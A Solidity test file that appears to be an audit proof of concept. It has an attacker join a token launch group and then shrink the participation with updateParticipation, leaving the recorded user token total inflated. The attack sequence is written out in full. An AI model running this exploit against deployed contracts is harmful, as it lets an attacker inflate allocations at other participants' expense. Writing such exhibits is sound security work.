// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L00_r5 is ExhibitHarness {
    bytes32 internal constant ATTACK_GROUP = keccak256("attackGroup");
    bytes32 internal constant ATTACK_USER = keccak256("attackerUser");
    bytes32 internal constant PART1 = keccak256("part1");
    bytes32 internal constant PART2 = keccak256("part2");

    function _createAttackGroup() private returns (bytes32 groupId) {
        groupId = ATTACK_GROUP;
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate(bytes32 groupId, address attacker) private {
        uint256 amt = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: PART1,
            userId: ATTACK_USER,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.participate(req, sig);
    }

    function _update(bytes32 groupId, address attacker) private {
        uint256 amt = 500 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: ATTACK_USER,
            userAddress: attacker,
            tokenAmount: amt,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        bytes32 groupId = _createAttackGroup();

        uint256 fundAmt = 1000 * 10 ** launch.tokenDecimals();
        vm.prank(user1);
        currency.transfer(attacker, fundAmt);

        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);

        _participate(groupId, attacker);
        _update(groupId, attacker);

        ParticipationInfo memory info = launch.getParticipationInfo(PART2);
        uint256 userTokens = launch.getUserTokensByLaunchGroup(groupId, ATTACK_USER);

        assertEq(info.tokenAmount, 500 * 10 ** launch.tokenDecimals(), "tokenAmount");
        assertEq(info.currencyAmount, 50 * 10 ** launch.tokenDecimals(), "currencyAmount");
        assertEq(userTokens, 950 * 10 ** launch.tokenDecimals(), "userTokens miscomputed");
    }
}
